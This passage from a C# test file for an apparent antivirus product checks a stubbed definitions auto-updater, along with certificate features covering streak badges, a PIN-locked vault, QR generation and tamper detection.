            string bundleSha256 = Convert.ToHexString(System.Security.Cryptography.SHA256.HashData(bundleBytes)).ToLowerInvariant();
            var manifestObj = new GitHubThreatDefinitionManifest(
                SchemaVersion: "2.0",
                ManifestVersion: "2026.12.08-pack2",
                ReleasedAtUtc: DateTimeOffset.UtcNow,
                PublisherIdentity: SecureUpdateManager.TrustedPublisherIdentity,
                DownloadUrl: "https://raw.githubusercontent.com/fenibdnew/KIRON-PROHORI/main/threat-definitions/rules-v2.json",
                RulesPayloadSha256: bundleSha256,
                Rsa2048SignatureBase64: "SIGNED_MANIFEST");

            string manifestJson = JsonSerializer.Serialize(manifestObj);
            string sameVersionReleaseJson = $"{{\"tag_name\":\"v{AboutBrandMetadata.ProductVersion}\",\"assets\":[]}}";

            var stubHandler = new StubHttpMessageHandler(req =>
            {
                string url = req.RequestUri?.ToString() ?? string.Empty;
                string? ifNoneMatch = req.Headers.TryGetValues("If-None-Match", out var vals) ? vals.FirstOrDefault() : null;

                if (url.EndsWith("latest-manifest.json", StringComparison.OrdinalIgnoreCase))
                {
                    if (ifNoneMatch == "\"etag-pack2\"")
                    {
                        return new System.Net.Http.HttpResponseMessage(System.Net.HttpStatusCode.NotModified);
                    }
                    var resp = new System.Net.Http.HttpResponseMessage(System.Net.HttpStatusCode.OK)
                    {
                        Content = new StringContent(manifestJson, Encoding.UTF8, "application/json")
                    };
                    resp.Headers.ETag = new System.Net.Http.Headers.EntityTagHeaderValue("\"etag-pack2\"");
                    return resp;
                }

                if (url.EndsWith("rules-v2.json", StringComparison.OrdinalIgnoreCase))
                {
                    return new System.Net.Http.HttpResponseMessage(System.Net.HttpStatusCode.OK)
                    {
                        Content = new ByteArrayContent(bundleBytes)
                    };
                }

                if (url.EndsWith("releases/latest", StringComparison.OrdinalIgnoreCase))
                {
                    if (ifNoneMatch == "\"etag-rel-same\"")
                    {
                        return new System.Net.Http.HttpResponseMessage(System.Net.HttpStatusCode.NotModified);
                    }
                    var resp = new System.Net.Http.HttpResponseMessage(System.Net.HttpStatusCode.OK)
                    {
                        Content = new StringContent(sameVersionReleaseJson, Encoding.UTF8, "application/json")
                    };
                    resp.Headers.ETag = new System.Net.Http.Headers.EntityTagHeaderValue("\"etag-rel-same\"");
                    return resp;
                }

                return new System.Net.Http.HttpResponseMessage(System.Net.HttpStatusCode.NotFound);
            });

            using var updater = new LiveSilentAutoUpdater(
                pipeline,
                pipeline.NotificationManager,
                customStateDirectory: tempDir,
                customHttpHandler: stubHandler);

            var observedStates = new List<LiveAutoUpdateState>();
            updater.StatusChanged += snap => observedStates.Add(snap.CurrentState);

            // Manual Check #1: Applies verified pack live without restart and records defeated families
            var manual1 = await updater.CheckAndApplyManualUpdateAsync();
            Assert.True(manual1.DefinitionsAppliedInMemory);
            Assert.Equal(LiveAutoUpdateState.UpToDate, manual1.UpdateState);
            Assert.Contains(LiveAutoUpdateState.AutoUpdateRunning, observedStates);
            Assert.Contains("LummaC2 Clipboard Infostealer (2026 Variant)", updater.GetDefeatedMalwareFamilies());
            Assert.Contains("USB Shortcut Worms (.lnk / Autorun.inf / VBScript)", updater.GetDefeatedMalwareFamilies());

            var history = updater.GetUpdateHistory();
            Assert.True(history.Count >= 2);
            Assert.Equal("Manual Check", history[0].TriggerSource);
            Assert.Equal("2026.12.08-pack2", history[0].PackVersion);

            // Manual Check #2: Already current (HTTP 304) -> displays "System is Up to Date (Auto-Update Active)"
            var manual2 = await updater.CheckAndApplyManualUpdateAsync();
            Assert.True(manual2.DefinitionsNotModified304);
            Assert.Equal("System is Up to Date (Auto-Update Active)", manual2.StatusBannerMessage);

            var snapshot = updater.GetStatusSnapshot();
            Assert.Contains("Auto-Update Active", snapshot.TrayStatusLine);
            Assert.True(File.Exists(Path.Combine(tempDir, "live-update-history.json")));
        }
        finally
        {
            Directory.Delete(tempDir, recursive: true);
        }
    }

    // =========================================================================
    // 47. DIGITAL MAGIC CERTIFICATE, STREAK BADGES, AES-256-GCM OWNER PIN &
    //     TAMPER-PROOF OFFLINE QR VERIFICATION
    // =========================================================================
    [Fact]
    public void Test47_DigitalMagicCertificate_MachineId_StreakBadges_AesGcmPin_Qr_AndTamperDetection()
    {
        string tempDir = Path.Combine(Path.GetTempPath(), $"kp_test47_cert_{Guid.NewGuid():N}");
        Directory.CreateDirectory(tempDir);

        try
        {
            // 1. Machine ID & Free License ID determinism + public masking
            string mch1 = DigitalMagicCertificateManager.DetectDeterministicMachineId("WIN11-UNIT-SEED-2026");
            string mch2 = DigitalMagicCertificateManager.DetectDeterministicMachineId("WIN11-UNIT-SEED-2026");
            Assert.Equal(mch1, mch2);
            Assert.StartsWith("KP-MCH-", mch1);
            Assert.Equal(19, mch1.Length);

            var installUtc = new DateTimeOffset(2025, 1, 15, 10, 30, 0, TimeSpan.Zero);
            string lic1 = DigitalMagicCertificateManager.ComputeDeterministicFreeLicenseId(mch1, installUtc);
            string lic2 = DigitalMagicCertificateManager.ComputeDeterministicFreeLicenseId(mch1, installUtc);
            Assert.Equal(lic1, lic2);
            Assert.StartsWith("KP-FREE-", lic1);
            Assert.Equal(17, lic1.Length);

            Assert.Equal("+880 18***416", DigitalMagicCertificateManager.MaskMobileNumber("+880 1812345416"));
            Assert.EndsWith("****", DigitalMagicCertificateManager.MaskMachineId(mch1));

            // 2. Streak calculation (Years / Months / Weeks / Days) & all 5 Milestone Badges
            var s1 = DigitalMagicCertificateManager.CalculateStreakAndBadges(1, 1);
            Assert.Equal(new[] { "Day 1 Initiated" }, s1.UnlockedBadgeTitles);

            var s7 = DigitalMagicCertificateManager.CalculateStreakAndBadges(7, 7);
            Assert.Contains("7-Day Sentinel", s7.UnlockedBadgeTitles);
            Assert.Equal(1, s7.Weeks);
            Assert.Equal(0, s7.Days);

            var s30 = DigitalMagicCertificateManager.CalculateStreakAndBadges(30, 30);
            Assert.Contains("30-Day Guardian", s30.UnlockedBadgeTitles);
            Assert.Equal(1, s30.Months);

            var s90 = DigitalMagicCertificateManager.CalculateStreakAndBadges(90, 90);
            Assert.Contains("90-Day Shield Master", s90.UnlockedBadgeTitles);
            Assert.Equal(3, s90.Months);

            // 404 days = 1y (365) + 1m (30) + 1w (7) + 2d (2)
            var s404 = DigitalMagicCertificateManager.CalculateStreakAndBadges(404, 404);
            Assert.Equal(1, s404.Years);
            Assert.Equal(1, s404.Months);
            Assert.Equal(1, s404.Weeks);
            Assert.Equal(2, s404.Days);
            Assert.Equal(5, s404.UnlockedBadgeTitles.Count);
            Assert.Contains("1-Year Cyber Legend", s404.UnlockedBadgeTitles);

            // 3. Daily Protection Checkpoint chain persistence & tamper detection
            var mgr = new DigitalMagicCertificateManager(tempDir);
            var cpDay1 = mgr.RecordDailyCheckpointAndGetStreak(installUtc, "WIN11-UNIT-SEED-2026");
            Assert.True(cpDay1.CheckpointChainValid);
            Assert.Equal(1, cpDay1.Streak.TotalDailyCheckpoints);

            var cpDay8 = mgr.RecordDailyCheckpointAndGetStreak(installUtc.AddDays(7), "WIN11-UNIT-SEED-2026");
            Assert.True(cpDay8.CheckpointChainValid);
            Assert.Equal(2, cpDay8.Streak.TotalDailyCheckpoints);
            Assert.Equal(8, cpDay8.Streak.TotalDays);
            Assert.Contains("7-Day Sentinel", cpDay8.Streak.UnlockedBadgeTitles);

            // 4. Generate Signed Digital Magic Certificate with AES-256-GCM Owner Privacy PIN
            var ownerInput = new CertificateOwnerProfileInput(
                FullName: "Arifuzzaman Kiron",
                MobileNumber: "+880 1812345416",
                Address: "House 12, Road 4, Feni, Bangladesh",
                Country: "Bangladesh",
                OwnerPrivacyPin: "246810");

            GeneratedDigitalCertificate cert = mgr.GenerateSignedCertificate(
                ownerInput,
                currentUtcOverride: installUtc.AddDays(95),
                machineIdOverride: "WIN11-UNIT-SEED-2026");

            Assert.StartsWith("https://fenibdnew.github.io/KIRON-PROHORI/#verify?p=", cert.VerificationQrUrl);
            Assert.Contains("&s=", cert.VerificationQrUrl);
            Assert.Equal(mch1, cert.FullMachineId);
            Assert.Equal(lic1, cert.FreeLicenseId);
            Assert.Equal("+880 18***416", cert.MaskedMobile);
            Assert.Contains("90-Day Shield Master", cert.Streak.UnlockedBadgeTitles);

            // Ensure plaintext private fields NEVER leak inside the public payload Base64Url JSON
            string decodedPayloadJson = Encoding.UTF8.GetString(DigitalMagicCertificateManager.Base64UrlDecode(cert.PayloadBase64Url));
            Assert.DoesNotContain("House 12, Road 4", decodedPayloadJson);
            Assert.DoesNotContain("1812345416", decodedPayloadJson);
            Assert.DoesNotContain(mch1, decodedPayloadJson);

            // 5. Verify authentic QR payload & reject any single-character tamper immediately
            CertificateVerificationResult verified = DigitalMagicCertificateManager.VerifyCertificateParameters(
                cert.PayloadBase64Url,
                cert.IntegritySignatureBase64Url);
            Assert.True(verified.IsValid);
            Assert.Equal("VERIFIED_AUTHENTIC", verified.StatusCode);
            Assert.NotNull(verified.Payload);
            Assert.Equal("Arifuzzaman Kiron", verified.Payload!.HolderName);

            char flipped = cert.PayloadBase64Url[0] == 'A' ? 'B' : 'A';
            string tamperedPayload = flipped + cert.PayloadBase64Url.Substring(1);
            CertificateVerificationResult tamperedResult = DigitalMagicCertificateManager.VerifyCertificateParameters(
                tamperedPayload,
                cert.IntegritySignatureBase64Url);
            Assert.False(tamperedResult.IsValid);
            Assert.Equal("INVALID_TAMPERED_CERTIFICATE", tamperedResult.StatusCode);
            Assert.Contains("INVALID / TAMPERED CERTIFICATE", tamperedResult.Message);

            char flippedSig = cert.IntegritySignatureBase64Url[0] == 'A' ? 'B' : 'A';
            string tamperedSig = flippedSig + cert.IntegritySignatureBase64Url.Substring(1);
            CertificateVerificationResult tamperedSigResult = DigitalMagicCertificateManager.VerifyCertificateParameters(
                cert.PayloadBase64Url,
                tamperedSig);
            Assert.False(tamperedSigResult.IsValid);

            // 6. AES-256-GCM Owner PIN lock/unlock verification
            PrivateCertificateSecrets? wrongPinUnlock = DigitalMagicCertificateManager.TryUnlockPrivateVaultWithPin(
                verified.Payload.PrivateVault,
                "999999");
            Assert.Null(wrongPinUnlock);

            PrivateCertificateSecrets? ownerUnlock = DigitalMagicCertificateManager.TryUnlockPrivateVaultWithPin(
                verified.Payload.PrivateVault,
                "246810");
            Assert.NotNull(ownerUnlock);
            Assert.Equal("+880 1812345416", ownerUnlock!.FullMobileNumber);
            Assert.Equal("House 12, Road 4, Feni, Bangladesh", ownerUnlock.FullAddress);
            Assert.Equal(mch1, ownerUnlock.FullMachineId);

            // 7. Pure-managed offline ISO/IEC 18004 QR Code matrix generation
            QrMatrixResult qr = PureManagedQrCodeGenerator.EncodeText(cert.VerificationQrUrl);
            Assert.InRange(qr.Version, 1, 40);
            Assert.Equal(qr.Version * 4 + 17, qr.Size);
            // Verify top-left 7x7 finder pattern corners & center module
            Assert.True(qr.Modules[0, 0]);
            Assert.True(qr.Modules[0, 6]);
            Assert.True(qr.Modules[6, 0]);
            Assert.True(qr.Modules[3, 3]);
            Assert.False(qr.Modules[1, 1]);
        }
        finally
        {
            Directory.Delete(tempDir, recursive: true);
        }
    }

    private sealed class StubHttpMessageHandler : System.Net.Http.HttpMessageHandler
    {
        private readonly Func<System.Net.Http.HttpRequestMessage, System.Net.Http.HttpResponseMessage> _responder;
        public StubHttpMessageHandler(Func<System.Net.Http.HttpRequestMessage, System.Net.Http.HttpResponseMessage> responder) => _responder = responder;
        protected override Task<System.Net.Http.HttpResponseMessage> SendAsync(System.Net.Http.HttpRequestMessage request, CancellationToken cancellationToken) =>
            Task.FromResult(_responder(request));
    }

    private sealed class SynchronousProgress : IProgress<ScanProgressUpdate>
    {
        private readonly List<ScanProgressUpdate> _sink;
        public SynchronousProgress(List<ScanProgressUpdate> sink) => _sink = sink;
        public void Report(ScanProgressUpdate value) => _sink.Add(value);
    }
}

